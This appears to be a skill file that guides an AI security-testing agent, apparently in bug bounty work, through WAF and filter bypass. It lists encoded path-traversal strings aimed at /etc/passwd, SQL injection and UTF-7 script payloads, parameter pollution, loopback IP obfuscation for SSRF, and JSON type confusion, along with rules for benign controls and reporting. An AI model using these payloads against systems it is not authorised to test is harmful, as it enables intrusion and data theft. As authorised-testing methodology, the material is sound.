---
name: waf-encoding-bypass
description: WAF and filter bypass through advanced encoding — double URL encoding, overlong UTF-8, charset tricks, parameter pollution, IP obfuscation, JSON shape changes, and bypass-differential discipline. Use when a payload is blocked, normalized, or silently rewritten, or when the target sits behind a WAF/CDN and the underlying injection is otherwise reachable.
---

# WAF / ENCODING BYPASS — SIGNATURE DEFEAT WITHOUT LYING

A WAF block is **not** a negative result and **not** a finding. It is a
statement that the bytes you sent matched a signature. The vulnerability may
be entirely reachable through {encode} order, parser disagreement, or a charset
the signature does not model. This playbook is about sending the *same logical
attack* in a representation the control does not recognise, and proving the
difference.

Load `advanced-techniques` for the tool-level instances; this reference is the
discipline and the concrete encoding catalogue.

---

## THE ONE RULE: A BYPASS IS A DIFFERENTIAL

You never report "WAF bypassed" on its own. A bypass is a *means*. The finding
is the underlying vulnerability, demonstrated by a working request.

Every probe therefore ships with a **benign control** in the same session,
against the same endpoint, with the same identity:

```
control: GET /api/file?path=readme.txt          -> 200, ordinary file
probe:   GET /api/file?path=%252e%252e%252fetc%2fpasswd -> 200, /etc/passwd
```

If the control and the probe produce the *same* response, the "bypass" is not
established — either the control is also blocked (test never reached), or the
probe was normalised back to benign. Both are UNKNOWN, not negative.

The runtime's mutation engine (`encoding_mutation` in the security core) emits
these variant sets deterministically, each carrying its benign control. Prefer
it to hand-encoding: hand-encoding is where double/single encoding and
overlong forms get typo'd into something the app does not decode either.

---

## THE MLP — WAF'S OWN BLIND SPOTS

WAF signature engines work on a decoded, normalised view. The bypass families
below exploit **a gap between the WAF's view and the application's view**.

### 1. Decode-order differential (double encoding)

The WAF decodes once; the framework decodes again at the sink.

```
../          blocked
%2e%2e%2f    blocked (WAF decodes it)
%252e%252e%252f   WAF sees %2e%2e%2f (".")
                  app decodes again -> ../      <-- reaches the filesystem
```

Try: `%252f` `%252e` `%255c`, double-encoded `%2500`, and mixed `%25%32%65`.
The same trick works on JSON string escapes (`\u002e`), form bodies, and
`X-Forwarded` style headers a second component re-parses.

### 2. Overlong / non-shortest UTF-8

IIS, legacy ASP.NET, and some Java stacks accept overlong encodings of ASCII.

```
/  = %c0%af   (overlong 2-byte)
\  = %c0%5c
.  = %c0%ae
.. = %c0%ae%c0%ae   or  %c1%1c
```

Modern servers reject overlong forms; test it anyway where the fingerprint says
IIS/legacy — if the framework both accepts it and the WAF only matches ASCII,
the bypass is the app accepting it.

### 3. Charset mismatch (UTF-7 and friends)

If the response/request declares a charset the WAF does not normalise, the
browser (or the decoder) can render a payload the signature never saw.

```
Content-Type: text/html; charset=utf-7
+ADw-script+AD4-alert(1)+ADc-+ADw-/script+AD4-
```

UTF-7 `+ADw` = `<`, `+AD4` = `>`. Also test ISO-8859-1 double-byte traps
(`%c0%bc` in some GBK/CP decoders = `<`), and MIME charset in the body.

### 4. HTTP parameter pollution (HPP)

Two parsers, two answers. A WAF keys on the first `param`; the framework takes
the last, or concatenates.

```
?id=1&id=' OR 1=1--        (WAF sees 1, app may use the SQL)
?id=safe&id=../etc/passwd  (allowlist check on first, traversal on last)
```

Reverse the order too (`?id=payload&id=safe`) — frameworks disagree (PHP last,
ASP.NET first, some Java frameworks concatenate). Test HPP on Cookie,
POST body, and every query parameter individually.

### 5. Whitespace / separator substitution

SQL and shell grammars accept more whitespace spellings than a signature does.

```
SELECT/**/1                    comment as space
SELECT%09FROM                  tab
SELECT%0aFROM                  newline
'%0d%0a'                       CRLF for header-ish sinks
```

For path handling: `..;/`, `..%2f`, `....//`, `..\`, `.` + `%00`, and
`;param` path parameters that some routers strip and others don't.

### 6. Case toggling and comment splitting

`UNION` -> `UnIoN` -> `UN/**/ION` -> `U%4eION`. Defeats case-sensitive or
literal-token signatures; has no effect on the SQL parser.

### 7. IP address obfuscation (SSRF / allowlists)

```
127.0.0.1      = 2130706433      (dword)
               = 0x7f000001      (hex)
               = 0177.0.0.1      (octal)
               = 127.1           (short)
               = [::1] / [::ffff:127.0.0.1]
               = 127.0.0.1.nip.io (DNS rebinding / resolves loopback)
```

A string-match allowlist on dotted-decimal misses every one of these.

### 8. JSON shape and type confusion

A literal signature for `{"admin":true}` misses:

```
{"admin":"true"}          quoted bool -> coerced by loose parsers
{"admin":[true]}          array wrapper
{"data":{"admin":true}}   nested
{"admin":1}               numeric truthiness
```

Combine with duplicate keys (`{"role":"user","role":"admin"}`) — JSON parsers
differ on first-wins vs last-wins.

### 9. NUL / truncation

```
path=../../etc/passwd%00.png     suffix check sees .png, sink stops at NUL
param=value%00&extra=            some decoders truncate at NUL
```

Mostly legacy; cheap to try where the stack is old.

### 10. HTTP method and framing

When the WAF rules are per-method, change the verb the backend honours:
`X-HTTP-Method-Override`, `X-HTTP-Method: DELETE`, `?_method=DELETE`, a `GET`
with a body that the backend promotes to `POST`. For proxy disagreement, this
becomes request smuggling — see `hunt-desync` and use the `http` tool for raw
framing, not `httpflow`.

---

## BUDGET AND STOP CONDITIONS

A WAF bypass hunt dies when it becomes an unanchored payload fuzz. Bound it:

```
budget: families × endpoints × parameters
  families: only those whose backend semantics apply (path -> traversal,
            sql -> whitespace/case, reflection -> entity/charset, ssrf -> ip)
  per family: the 2-4 variants that decode differently, not 50
stop:
  proven -> the underlying class is a confirmed finding; stop encoding, report impact
  control also blocked -> UNKNOWN (excluded WAF for the whole path), not negative
  no differential across the family cap -> record unproven, move to next family
```

A bypass that produces a *different error* is interesting (the WAF let it
through and the app choked) — that is the point to switch from WAF-bypass
thinking to the underlying injection class and load `hunt-sqli`/`hunt-xss`/
`hunt-path-traversal` for the real proof.

---

## WHAT YOU REPORT

- The **underlying vulnerability** with the encoded request that reaches it and
  the benign control that was blocked or normalised. Title it by the impact
  (path traversal, SQLi, SSRF), not by "WAF bypass".
- A WAF-bypass-only result with **no** impact is NOT SUBMIT alone (see
  `security-arsenal` NEVER SUBMIT). It becomes an informative at most, and only
  if the program rewards defence-evasion notes.
- If the only thing you have is "signature X is not in the WAF", you have a
  *hypothesis about the control*, not a finding about the app. Say so.

---

## ANTI-PATTERNS

- Sending 200 payload variants with no control -> nothing is provable.
- Reporting "Cloudflare bypassed" -> the WAF is not the asset; the app is.
- Treating a 403 as proof the payload is safe -> it is proof the WAF saw it.
- Ignoring the response body when status is 200 -> WAFs often return 200 with a
  block page. Compare body and headers, not just status.
- Forgetting that `%25` in a URL may be decoded by the *client library* before
  it hits the wire — use the `http` tool for wire-exact bytes when the harness
  normalises.